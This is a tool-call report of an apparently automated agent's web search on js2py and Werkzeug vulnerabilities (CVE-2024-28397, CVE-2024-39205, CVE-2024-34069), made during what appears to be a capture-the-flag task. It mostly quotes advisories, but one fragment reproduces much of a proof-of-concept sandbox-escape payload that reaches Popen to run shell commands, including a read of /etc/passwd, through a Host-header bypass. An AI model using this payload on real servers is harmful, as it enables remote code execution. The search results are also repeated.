# Tool Call Report: web_search

## Basic Info

- **Tool**: web_search
- **Task**: 1-1-6
- **Call ID**: 3KYZWFWDwVM8pn5ZJyK8gnHEWHo

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
max_refined_size: 15360
max_results: 10
query: '"Dalgona" "Umbrella" xss github python werkzeug js2py source code'
``````````

## Execution Result

(empty)

## STDOUT

``````````
## Web Search: "Dalgona" "Umbrella" xss github python werkzeug js2py source code

Search completed, found **10** results.

## Search Result Snippets (10 results)

1. **GitHub - Marven11/CVE-2024-28397-js2py-Sandbox-Escape: CVE-2024-28397: js2py sandbox escape, bypass pyimport restriction. · GitHub**
   URL: https://github.com/Marven11/CVE-2024-28397-js2py-Sandbox-Escape
   Snippet: 中文

Analysis (Chinese)

Analysis (English)

`js2py` is a popular python package that can evaluate javascript code inside python interpreter. It is used by various web scrapers to parse javascript code on the website.

There exists a vulnerability in the implementation of a global variable inside `js2py`, allowing an attacker obtaining a reference to a python object in the js2py environment, thus enabling the attacker to escape JS environment and execute arbitrary commands on the host. [...] Version number of the affected component:
  + latest js2py (<=0.74) that runs under python 3
 affected products:
  + pyload/pyload
  + VeNoMouS/cloudscraper (use js2py as a optional 'js interpreter')
  + dipu-bd/lightnovel-crawler
 The steps to reproduce:
  + install python3 under 3.12, currently `js2py` don't support python3.12.
  + Run `pip install js2py` to install `js2py` and execute `poc.py`, which would try to execute `head -n 1 /etc/passwd; calc; gnome-calculator; kcalc;` on the host. [...] | Name | Name | Last commit message | Last commit date |
 ---  --- |
| README.md | README.md |  |  |
| README\_zh.md | README\_zh.md |  |  |
| affected\_version\_test.txt | affected\_version\_test.txt |  |  |
| analysis\_en.md | analysis\_en.md |  |  |
| analysis\_zh.md | analysis\_zh.md |  |  |
| fix.py | fix.py |  |  |
| patch.txt | patch.txt |  |  |
| poc.py | poc.py |  |  |
| requirements.txt | requirements.txt |  |  |
|  |

## Repository files navigation

## Introduction

中文

2. **js2py allows remote code execution · CVE-2024-28397 · GitHub Advisory Database · GitHub**
   URL: https://github.com/advisories/GHSA-h95x-26f3-88hr
   Snippet: The product constructs all or part of a code segment using externally-influenced input from an upstream component, but it does not neutralize or incorrectly neutralizes special elements that could modify the syntax or behavior of the intended code segment.  Learn more on MITRE.

### CVE ID

CVE-2024-28397

### GHSA ID

### Source code

Loading  Checking history

### Uh oh!

There was an error while loading. Please reload this page. [...] Integrity None

Availability None

CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N

### EPSS score

(91st percentile)

### Weaknesses

   Weakness CWE-94 

#### Improper Control of Generation of Code ('Code Injection') [...] Published to the GitHub Advisory Database Jun 20, 2024

Reviewed Jun 20, 2024

Last updated Aug 4, 2024

### Severity

High 

/ 10

#### CVSS v4 base metrics

##### Exploitability Metrics

Attack Vector Network

Attack Complexity Low

Attack Requirements None

Privileges Required None

User interaction Passive

##### Vulnerable System Impact Metrics

Confidentiality High

Integrity High

Availability High

##### Subsequent System Impact Metrics

Confidentiality None

Integrity None

3. **pyload-ng vulnerable to RCE with js2py sandbox escape · CVE-2024-39205 · GitHub Advisory Database · GitHub**
   URL: https://github.com/advisories/GHSA-r9pp-r4xf-597r
   Snippet: ### Details

js2py has a vulnerability of sandbox escape assigned as CVE-2024-28397, which is used by the `/flash/addcrypted2` API endpoint of pyload-ng. Although this endpoint is designed to only accept localhost connection, we can bypass this restriction using HTTP Header, thus accessing this API and achieve RCE.

### PoC

The PoC is provided as `poc.py` below, you can modify the shell command it execute: [...] import socket import base64 from urllib parse import quote host port = input"host: " int input"port: " payload = """// [+] command goes here:let cmd = "head -n 1 /etc/passwd; calc; gnome-calculator;"let hacked, bymarve, n11let getattr, obj hacked = Object.getOwnPropertyNames({})bymarve = hacked.__getattribute__n11 = bymarve("__getattribute__")obj = n11("__class__").__base__getattr = obj.__getattribute__ function findpopen(o) { let result; for(let i in o.__subclasses__()) { let item = [...] Attack Complexity Low

Attack Requirements None

Privileges Required None

User interaction None

##### Vulnerable System Impact Metrics

Confidentiality High

Integrity High

Availability High

##### Subsequent System Impact Metrics

Confidentiality None

Integrity None

Availability None

CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N

### EPSS score

(97th percentile)

### Weaknesses

   Weakness CWE-94 

#### Improper Control of Generation of Code ('Code Injection')

4. **pyload-ng vulnerable to RCE with js2py sandbox escape ...**
   URL: https://github.com/advisories/GHSA-25pw-q952-x37g
   Snippet: GitHub is where people build software. More than 225 million people use GitHub to discover, fork, and contribute to over 800 million

5. **pyload-ng js2py - Remote Code Execution (CVE-2024- ...**
   URL: https://pentest-tools.com/vulnerabilities-exploits/pyload-ng-js2py-remote-code-execution_23131
   Snippet: An issue in the component js2py.disable_pyimport() of js2py up to v0.74 allows attackers to execute arbitrary code via a crafted API call..

6. **RCE with js2py sandbox escape**
   URL: https://github.com/pyload/pyload/security/advisories/GHSA-r9pp-r4xf-597r
   Snippet: Any pyload-ng running under python3.11 or below are vulnerable under RCE. Attacker can send a request containing any shell command and the

7. **Pyload RCE (CVE-2024-39205) with js2py sandbox escape (CVE-2024-28397) | Metasploit Module**
   URL: https://www.rapid7.com/db/modules/exploit/linux/http/pyload_js2py_cve_2024_39205
   Snippet: CVE-2024-28397 is sandbox escape in js2py (<=0.74) which is a popular python package that can evaluate javascript code inside a python interpreter. The vulnerability allows for an attacker to obtain a reference to a python object in the js2py environment enabling them to escape the sandbox, bypass pyimport restrictions and execute arbitrary commands on the host. At the time of writing no patch has been released, version 0.74 is the latest version of js2py which was released Nov 6, 2022. [...] CVE-2024-39205 is an remote code execution vulnerability in Pyload (<=0.5.0b3.dev85) which is an open-source download manager designed to automate file downloads from various online sources. Pyload is vulnerable because it exposes the vulnerable js2py functionality mentioned above on the /flash/addcrypted2 API endpoint. This endpoint was designed to only accept connections from localhost but by manipulating the HOST header we can bypass this restriction in order to access the API to achieve [...] ```

### Prioritise with Active Threat Intelligence

With curated Threat Intelligence, you can see which vulnerabilities truly put you at risk, prioritize what matters most, and act before attackers do.

Explore Intelligence Hub

8. **Werkzeug debugger vulnerable to remote execution when interacting with attacker controlled domain · CVE-2024-34069 · GitHub Advisory Database · GitHub**
   URL: https://github.com/advisories/ghsa-2g68-c3qc-8985
   Snippet: ## Description

The debugger in affected versions of Werkzeug can allow an attacker to execute code on a developer's machine under some circumstances. This requires the attacker to get the developer to interact with a domain and subdomain they control, and enter the debugger PIN, but if they are successful it allows access to the debugger even if it is only running on localhost. This also requires the attacker to guess a URL in the developer's application that will trigger the debugger. [...] High severity   GitHub Reviewed   Published May 5, 2024 in  pallets/werkzeug  • Updated Feb 21, 2025

## Package

Werkzeug  (pip)

## Affected versions

< 3.0.3

## Patched versions

3.0.3

## Description [...] Skip to content   
 
 

## Navigation Menu

Sign in

Appearance settings

Sign in

Sign up

Appearance settings

You signed in with another tab or window. Reload to refresh your session. You signed out in another tab or window. Reload to refresh your session. You switched accounts on another tab or window. Reload to refresh your session. Dismiss alert

{{ message }}

## Werkzeug debugger vulnerable to remote execution when interacting with attacker controlled domain

9. **CVE-2024-34069: Werkzeug Debugger RCE Vulnerability**
   URL: https://www.sentinelone.com/vulnerability-database/cve-2024-34069
   Snippet: Once these conditions are met, the attacker can execute arbitrary Python code through the debugger console, effectively achieving remote code execution on the developer's machine.

The vulnerability primarily affects development environments where the Werkzeug debugger is enabled. Production deployments should never have the debugger enabled, limiting the exposure to developer workstations. See the GitHub Security Advisory for additional technical details. [...] CVE-2024-34069 is a Cross-Site Request Forgery (CSRF) vulnerability in Werkzeug, a comprehensive WSGI web application library widely used in Python web development. The debugger component in affected versions of Werkzeug can allow an attacker to execute code on a developer's machine under specific circumstances. This requires the attacker to trick the developer into interacting with a domain and subdomain they control and entering the debugger PIN. If successful, this allows access to the [...] The vulnerability has been fixed in Werkzeug version 3.0.3. The fix is available in GitHub commit 3386395b24c7371db11a5b8eaac0c91da5362692. Users should update their Werkzeug installation using pip:

Additionally, security advisories have been issued by Fedora, Debian LTS, and NetApp.

### Workarounds

10. **NVD-CVE-2024-34069**
   URL: https://nvd.nist.gov/vuln/detail/cve-2024-34069
   Snippet: We have provided a link to this site because it has information that may be of interest to our users. NIST does not necessarily endorse the views expressed or the facts presented on this site. Further, NIST does not endorse any commercial products that may be advertised or available on this site.

You will now be directed to:

 
OKCancel  
   _facebook_ (link is external) # Thank you for visiting NIST.

## We hope your visit was informative. [...] We have provided a link to this site because it has information that may be of interest to our users. NIST does not necessarily endorse the views expressed or the facts presented on this site. Further, NIST does not endorse any commercial products that may be advertised or available on this site.

You will now be directed to:

 
OKCancel  
   _linkedin_ (link is external) # Thank you for visiting NIST.

## We hope your visit was informative. [...] We have provided a link to this site because it has information that may be of interest to our users. NIST does not necessarily endorse the views expressed or the facts presented on this site. Further, NIST does not endorse any commercial products that may be advertised or available on this site.

You will now be directed to:

 
OKCancel  
   _youtube_ (link is external) # Thank you for visiting NIST.

## We hope your visit was informative.


Fetching page content from **10** URLs (concurrency=5, timeout=10s)...

Page fetching complete: **10** succeeded, **0** failed/empty.
Starting AI content refinement...

AI refinement complete. Extracted **6** relevant fragments from 2 chunks.

# Web Search Results for: "Dalgona" "Umbrella" xss github python werkzeug js2py source code

## Distilled Content (6 fragments from 10 search results)

### Fragment 1 (Score: 0.95, Lines 135-179)

=== [3] pyload-ng vulnerable to RCE with js2py sandbox escape · CVE-2024-39205 · GitHub Advisory Database · GitHub ===
URL: https://github.com/advisories/GHSA-r9pp-r4xf-597r
Snippet: ### Details

js2py has a vulnerability of sandbox escape assigned as CVE-2024-28397, which is used by the `/flash/addcrypted2` API endpoint of pyload-ng. Although this endpoint is designed to only accept localhost connection, we can bypass this restriction using HTTP Header, thus accessing this API and achieve RCE.

### PoC

The PoC is provided as `poc.py` below, you can modify the shell command it execute: [...] import socket import base64 from urllib parse import quote host port = input"host: " int input"port: " payload = """// [+] command goes here:let cmd = "head -n 1 /etc/passwd; calc; gnome-calculator;"let hacked, bymarve, n11let getattr, obj hacked = Object.getOwnPropertyNames({})bymarve = hacked.__getattribute__n11 = bymarve("__getattribute__")obj = n11("__class__").__base__getattr = obj.__getattribute__ function findpopen(o) { let result; for(let i in o.__subclasses__()) { let item = [...] Attack Complexity Low

Attack Requirements None

Privileges Required None

User interaction None

##### Vulnerable System Impact Metrics

Confidentiality High

Integrity High

Availability High

##### Subsequent System Impact Metrics

Confidentiality None

Integrity None

Availability None

CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N

### EPSS score

(97th percentile)

### Weaknesses

   Weakness CWE-94 

#### Improper Control of Generation of Code ('Code Injection')
Content:
pyload-ng vulnerable to RCE with js2py sandbox escape · CVE-2024-39205 · GitHub Advisory Database · GitHub Skip to content You signed in with another tab or window. Reload to refresh your session. You signed out in another tab or window. Reload to refresh your session. You switched accounts on another tab or window. Reload to refresh your session. Dismiss alert pyload-ng vulnerable to RCE with js2py sandbox escape Critical severity GitHub Reviewed Published Sep 7, 2024 in pyload/pyload Updated Oct 28, 2024 Package pyload-ng pip Affected versions <= 0.5.0b3.dev85 Patched versions None Description Summary Any pyload-ng running under python3.11 or below are vulnerable under RCE. Attacker can send a request containing any shell command and the victim server will execute it immediately. Details js2py has a vulnerability of sandbox escape assigned as CVE-2024-28397 , which is used by the /flash/addcrypted2 API endpoint of pyload-ng. Although this endpoint is designed to only accept localhost connection, we can bypass this restriction using HTTP Header, thus accessing this API and achieve RCE. PoC The PoC is provided as poc.py below, you can modify the shell command it execute: import socket import base64 from urllib parse import quote host port input "host: " int input "port: " payload """ // [+] command goes here: hacked = Object.getOwnPropertyNames({}) bymarve = hacked.__getattribute__ n11 = bymarve("__getattribute__") obj = n11("__class__").__base__ getattr = obj.__getattribute__ n11 = findpopen(obj)(cmd, -1, null, -1, -1, -1, null, null, true).communicate() console.log(n11) """ crypted_b64 base64 b64encode b"1234" decode data f"package=pkg&crypted= quote crypted_b64 &jk= quote payload request f""" POST /flash/addcrypted2 HTTP/1.1 Host: 127.0.0.1:9666 Content-Type: application/x-www-form-urlencoded Content-Length: len data """ encode replace b" \n b" \r \n def main (): socket connect host port send request response recv 1024 decode print response if __name__ "__main__" main Impact Anyone who runs the latest version (<=0.5.0b3.dev85) of  pyload-ng under python3.11 or below. pyload-ng doesn't use js2py for python3.12 or above. References GHSA-r9pp-r4xf-597r https://github.com/Marven11/CVE-2024-28397-js2py-Sandbox-Escape GHSA-h95x-26f3-88hr https://nvd.nist.gov/vuln/detail/CVE-2024-39205 GammaC0de published to pyload/pyload Sep 7, 2024 Published to the GitHub Advisory Database Sep 9, 2024 Reviewed Sep 9, 2024 Last updated Oct 28, 2024 Severity Critical 9.3 CVSS overall score This score calculates overall vulnerability severity from 0 to 10 and is based on the Common Vulnerability Scoring System (CVSS). / 10 CVSS v4 base metrics Exploitability Metrics Attack Vector Network Attack Complexity Low Attack Requirements None Privileges Required None User interaction None Vulnerable System Impact Metrics Confidentiality High Integrity High Availability High Subsequent System Impact Metrics Confidentiality None Integrity None Availability None Learn more about base metrics CVSS v4 base metrics Exploitability Metrics Attack Vector: This metric reflects the context by which vulnerability exploitation is possible. This metric value (and consequently the resulting severity) will be larger the more remote (logically, and physically) an attacker can be in order to exploit the vulnerable system. The assumption is that the number of potential attackers for a vulnerability that could be exploited from across a network is larger than the number of potential attackers that could exploit a vulnerability requiring physical access to a device, and therefore warrants a greater severity. Attack Complexity: This metric captures measurable actions that must be taken by the attacker to actively evade or circumvent existing built-in security-enhancing conditions in order to obtain a working exploit. These are conditions whose primary purpose is to increase security and/or increase exploit engineering complexity. A vulnerability exploitable without a target-specific variable has a lower complexity than a vulnerability that would require non-trivial customi

### Fragment 2 (Score: 0.95, Lines 285-296)

=== [9] CVE-2024-34069: Werkzeug Debugger RCE Vulnerability ===
URL: https://www.sentinelone.com/vulnerability-database/cve-2024-34069
Snippet: Once these conditions are met, the attacker can execute arbitrary Python code through the debugger console, effectively achieving remote code execution on the developer's machine.

The vulnerability primarily affects development environments where the Werkzeug debugger is enabled. Production deployments should never have the debugger enabled, limiting the exposure to developer workstations. See the GitHub Security Advisory for additional technical details. [...] CVE-2024-34069 is a Cross-Site Request Forgery (CSRF) vulnerability in Werkzeug, a comprehensive WSGI web application library widely used in Python web development. The debugger component in affected versions of Werkzeug can allow an attacker to execute code on a developer's machine under specific circumstances. This requires the attacker to trick the developer into interacting with a domain and subdomain they control and entering the debugger PIN. If successful, this allows access to the [...] The vulnerability has been fixed in Werkzeug version 3.0.3. The fix is available in GitHub commit 3386395b24c7371db11a5b8eaac0c91da5362692. Users should update their Werkzeug installation using pip:

Additionally, security advisories have been issued by Fedora, Debian LTS, and NetApp.

### Workarounds
Content:
CVE-2024-34069: Werkzeug Debugger RCE Vulnerability Skip to main content OneCon26: Gain the advantage in the AI era. Oct. 20–22 in Las Vegas. Register Now Experiencing a breach? Blog Careers Get Started Contact Us Search Events Get Started Contact Us Vulnerability Database CVE-2024-34069 CVE-2024-34069: Werkzeug Debugger RCE Vulnerability CVE-2024-34069 is a remote code execution vulnerability in Werkzeug's debugger that enables attackers to execute arbitrary code on developer machines. This article covers technical details, affected versions, and mitigation. Published: January 28, 2026 CVE-2024-34069 Overview CVE-2024-34069 is a Cross-Site Request Forgery (CSRF) vulnerability in Werkzeug, a comprehensive WSGI web application library widely used in Python web development. The debugger component in affected versions of Werkzeug can allow an attacker to execute code on a developer's machine under specific circumstances. This requires the attacker to trick the developer into interacting with a domain and subdomain they control and entering the debugger PIN. If successful, this allows access to the debugger even when it is only running on localhost. Critical Impact Successful exploitation enables attackers to achieve remote code execution on developer machines through the Werkzeug debugger, potentially compromising development environments and source code repositories. Affected Products Palletsprojects Werkzeug (versions prior to 3.0.3) Debian Linux 11.0 Fedora 38 and 40 Discovery Timeline May 6, 2024 - CVE-2024-34069 published to NVD December 3, 2025 - Last updated in NVD database Technical Details for CVE-2024-34069 Vulnerability Analysis The vulnerability exists in Werkzeug's interactive debugger, which is commonly used during Python web application development with frameworks like Flask. The debugger provides an interactive console that allows developers to inspect variables and execute Python code when exceptions occur. The core issue is a Cross-Site Request Forgery weakness (CWE-352) in how the debugger handles cross-origin requests. While the debugger typically requires a PIN for authentication, an attacker controlling a malicious domain and subdomain can craft requests that bypass certain security controls when a developer is tricked into visiting the attacker's site. For successful exploitation, several conditions must be met: the attacker must control a domain the developer visits, the developer must enter the debugger PIN on the attacker's site, and the attacker must be able to guess a URL in the developer's application that will trigger the debugger. Despite these prerequisites, the attack vector is network-based and requires user interaction. Root Cause The vulnerability stems from insufficient cross-origin request validation in the Werkzeug debugger. The debugger did not adequately verify the origin of requests, allowing malicious sites to interact with the debugger interface running on localhost when combined with PIN entry from an unsuspecting developer. Attack Vector The attack leverages a network-based vector requiring social engineering. An attacker must: Set up a malicious domain and subdomain under their control Lure a developer to visit their malicious site while running a Werkzeug-based application with the debugger enabled Trick the developer into entering the debugger PIN Guess or enumerate a URL in the target application that triggers an exception and activates the debugger Once these conditions are met, the attacker can execute arbitrary Python code through the debugger console, effectively achieving remote code execution on the developer's machine. The vulnerability primarily affects development environments where the Werkzeug debugger is enabled. Production deployments should never have the debugger enabled, limiting the exposure to developer workstations. See the GitHub Security Advisory for additional technical details. Detection Methods for CVE-2024-34069 Indicators of Compromise Unexpected outbound connections from development machines to unfamiliar domains Unusual process spawning from Pytho



[... reached 15360 byte limit, 4 fragments remaining ...]

## Search Result Snippets (10 results)

1. **GitHub - Marven11/CVE-2024-28397-js2py-Sandbox-Escape: CVE-2024-28397: js2py sandbox escape, bypass pyimport restriction. · GitHub**
   URL: https://github.com/Marven11/CVE-2024-28397-js2py-Sandbox-Escape
   Snippet: 中文

Analysis (Chinese)

Analysis (English)

`js2py` is a popular python package that can evaluate javascript code inside python interpreter. It is used by various web scrapers to parse javascript code on the website.

There exists a vulnerability in the implementation of a global variable inside `js2py`, allowing an attacker obtaining a reference to a python object in the js2py environment, thus enabling the attacker to escape JS environment and execute arbitrary commands on the host. [...] Version number of the affected component:
  + latest js2py (<=0.74) that runs under python 3
 affected products:
  + pyload/pyload
  + VeNoMouS/cloudscraper (use js2py as a optional 'js interpreter')
  + dipu-bd/lightnovel-crawler
 The steps to reproduce:
  + install python3 under 3.12, currently `js2py` don't support python3.12.
  + Run `pip install js2py` to install `js2py` and execute `poc.py`, which would try to execute `head -n 1 /etc/passwd; calc; gnome-calculator; kcalc;` on the host. [...] | Name | Name | Last commit message | Last commit date |
 ---  --- |
| README.md | README.md |  |  |
| README\_zh.md | README\_zh.md |  |  |
| affected\_version\_test.txt | affected\_version\_test.txt |  |  |
| analysis\_en.md | analysis\_en.md |  |  |
| analysis\_zh.md | analysis\_zh.md |  |  |
| fix.py | fix.py |  |  |
| patch.txt | patch.txt |  |  |
| poc.py | poc.py |  |  |
| requirements.txt | requirements.txt |  |  |
|  |

## Repository files navigation

## Introduction

中文

2. **js2py allows remote code execution · CVE-2024-28397 · GitHub Advisory Database · GitHub**
   URL: https://github.com/advisories/GHSA-h95x-26f3-88hr
   Snippet: The product constructs all or part of a code segment using externally-influenced input from an upstream component, but it does not neutralize or incorrectly neutralizes special elements that could modify the syntax or behavior of the intended code segment.  Learn more on MITRE.

### CVE ID

CVE-2024-28397

### GHSA ID

### Source code

Loading  Checking history

### Uh oh!

There was an error while loading. Please reload this page. [...] Integrity None

Availability None

CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N

### EPSS score

(91st percentile)

### Weaknesses

   Weakness CWE-94 

#### Improper Control of Generation of Code ('Code Injection') [...] Published to the GitHub Advisory Database Jun 20, 2024

Reviewed Jun 20, 2024

Last updated Aug 4, 2024

### Severity

High 

/ 10

#### CVSS v4 base metrics

##### Exploitability Metrics

Attack Vector Network

Attack Complexity Low

Attack Requirements None

Privileges Required None

User interaction Passive

##### Vulnerable System Impact Metrics

Confidentiality High

Integrity High

Availability High

##### Subsequent System Impact Metrics

Confidentiality None

Integrity None

3. **pyload-ng vulnerable to RCE with js2py sandbox escape · CVE-2024-39205 · GitHub Advisory Database · GitHub**
   URL: https://github.com/advisories/GHSA-r9pp-r4xf-597r
   Snippet: ### Details

js2py has a vulnerability of sandbox escape assigned as CVE-2024-28397, which is used by the `/flash/addcrypted2` API endpoint of pyload-ng. Although this endpoint is designed to only accept localhost connection, we can bypass this restriction using HTTP Header, thus accessing this API and achieve RCE.

### PoC

The PoC is provided as `poc.py` below, you can modify the shell command it execute: [...] import socket import base64 from urllib parse import quote host port = input"host: " int input"port: " payload = """// [+] command goes here:let cmd = "head -n 1 /etc/passwd; calc; gnome-calculator;"let hacked, bymarve, n11let getattr, obj hacked = Object.getOwnPropertyNames({})bymarve = hacked.__getattribute__n11 = bymarve("__getattribute__")obj = n11("__class__").__base__getattr = obj.__getattribute__ function findpopen(o) { let result; for(let i in o.__subclasses__()) { let item = [...] Attack Complexity Low

Attack Requirements None

Privileges Required None

User interaction None

##### Vulnerable System Impact Metrics

Confidentiality High

Integrity High

Availability High

##### Subsequent System Impact Metrics

Confidentiality None

Integrity None

Availability None

CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N

### EPSS score

(97th percentile)

### Weaknesses

   Weakness CWE-94 

#### Improper Control of Generation of Code ('Code Injection')

4. **pyload-ng vulnerable to RCE with js2py sandbox escape ...**
   URL: https://github.com/advisories/GHSA-25pw-q952-x37g
   Snippet: GitHub is where people build software. More than 225 million people use GitHub to discover, fork, and contribute to over 800 million

5. **pyload-ng js2py - Remote Code Execution (CVE-2024- ...**
   URL: https://pentest-tools.com/vulnerabilities-exploits/pyload-ng-js2py-remote-code-execution_23131
   Snippet: An issue in the component js2py.disable_pyimport() of js2py up to v0.74 allows attackers to execute arbitrary code via a crafted API call..

6. **RCE with js2py sandbox escape**
   URL: https://github.com/pyload/pyload/security/advisories/GHSA-r9pp-r4xf-597r
   Snippet: Any pyload-ng running under python3.11 or below are vulnerable under RCE. Attacker can send a request containing any shell command and the

7. **Pyload RCE (CVE-2024-39205) with js2py sandbox escape (CVE-2024-28397) | Metasploit Module**
   URL: https://www.rapid7.com/db/modules/exploit/linux/http/pyload_js2py_cve_2024_39205
   Snippet: CVE-2024-28397 is sandbox escape in js2py (<=0.74) which is a popular python package that can evaluate javascript code inside a python interpreter. The vulnerability allows for an attacker to obtain a reference to a python object in the js2py environment enabling them to escape the sandbox, bypass pyimport restrictions and execute arbitrary commands on the host. At the time of writing no patch has been released, version 0.74 is the latest version of js2py which was released Nov 6, 2022. [...] CVE-2024-39205 is an remote code execution vulnerability in Pyload (<=0.5.0b3.dev85) which is an open-source download manager designed to automate file downloads from various online sources. Pyload is vulnerable because it exposes the vulnerable js2py functionality mentioned above on the /flash/addcrypted2 API endpoint. This endpoint was designed to only accept connections from localhost but by manipulating the HOST header we can bypass this restriction in order to access the API to achieve [...] ```

### Prioritise with Active Threat Intelligence

With curated Threat Intelligence, you can see which vulnerabilities truly put you at risk, prioritize what matters most, and act before attackers do.

Explore Intelligence Hub

8. **Werkzeug debugger vulnerable to remote execution when interacting with attacker controlled domain · CVE-2024-34069 · GitHub Advisory Database · GitHub**
   URL: https://github.com/advisories/ghsa-2g68-c3qc-8985
   Snippet: ## Description

The debugger in affected versions of Werkzeug can allow an attacker to execute code on a developer's machine under some circumstances. This requires the attacker to get the developer to interact with a domain and subdomain they control, and enter the debugger PIN, but if they are successful it allows access to the debugger even if it is only running on localhost. This also requires the attacker to guess a URL in the developer's application that will trigger the debugger. [...] High severity   GitHub Reviewed   Published May 5, 2024 in  pallets/werkzeug  • Updated Feb 21, 2025

## Package

Werkzeug  (pip)

## Affected versions

< 3.0.3

## Patched versions

3.0.3

## Description [...] Skip to content   
 
 

## Navigation Menu

Sign in

Appearance settings

Sign in

Sign up

Appearance settings

You signed in with another tab or window. Reload to refresh your session. You signed out in another tab or window. Reload to refresh your session. You switched accounts on another tab or window. Reload to refresh your session. Dismiss alert

{{ message }}

## Werkzeug debugger vulnerable to remote execution when interacting with attacker controlled domain

9. **CVE-2024-34069: Werkzeug Debugger RCE Vulnerability**
   URL: https://www.sentinelone.com/vulnerability-database/cve-2024-34069
   Snippet: Once these conditions are met, the attacker can execute arbitrary Python code through the debugger console, effectively achieving remote code execution on the developer's machine.

The vulnerability primarily affects development environments where the Werkzeug debugger is enabled. Production deployments should never have the debugger enabled, limiting the exposure to developer workstations. See the GitHub Security Advisory for additional technical details. [...] CVE-2024-34069 is a Cross-Site Request Forgery (CSRF) vulnerability in Werkzeug, a comprehensive WSGI web application library widely used in Python web development. The debugger component in affected versions of Werkzeug can allow an attacker to execute code on a developer's machine under specific circumstances. This requires the attacker to trick the developer into interacting with a domain and subdomain they control and entering the debugger PIN. If successful, this allows access to the [...] The vulnerability has been fixed in Werkzeug version 3.0.3. The fix is available in GitHub commit 3386395b24c7371db11a5b8eaac0c91da5362692. Users should update their Werkzeug installation using pip:

Additionally, security advisories have been issued by Fedora, Debian LTS, and NetApp.

### Workarounds

10. **NVD-CVE-2024-34069**
   URL: https://nvd.nist.gov/vuln/detail/cve-2024-34069
   Snippet: We have provided a link to this site because it has information that may be of interest to our users. NIST does not necessarily endorse the views expressed or the facts presented on this site. Further, NIST does not endorse any commercial products that may be advertised or available on this site.

You will now be directed to:

 
OKCancel  
   _facebook_ (link is external) # Thank you for visiting NIST.

## We hope your visit was informative. [...] We have provided a link to this site because it has information that may be of interest to our users. NIST does not necessarily endorse the views expressed or the facts presented on this site. Further, NIST does not endorse any commercial products that may be advertised or available on this site.

You will now be directed to:

 
OKCancel  
   _linkedin_ (link is external) # Thank you for visiting NIST.

## We hope your visit was informative. [...] We have provided a link to this site because it has information that may be of interest to our users. NIST does not necessarily endorse the views expressed or the facts presented on this site. Further, NIST does not endorse any commercial products that may be advertised or available on this site.

You will now be directed to:

 
OKCancel  
   _youtube_ (link is external) # Thank you for visiting NIST.

## We hope your visit was informative.


``````````

## STDERR

(empty)
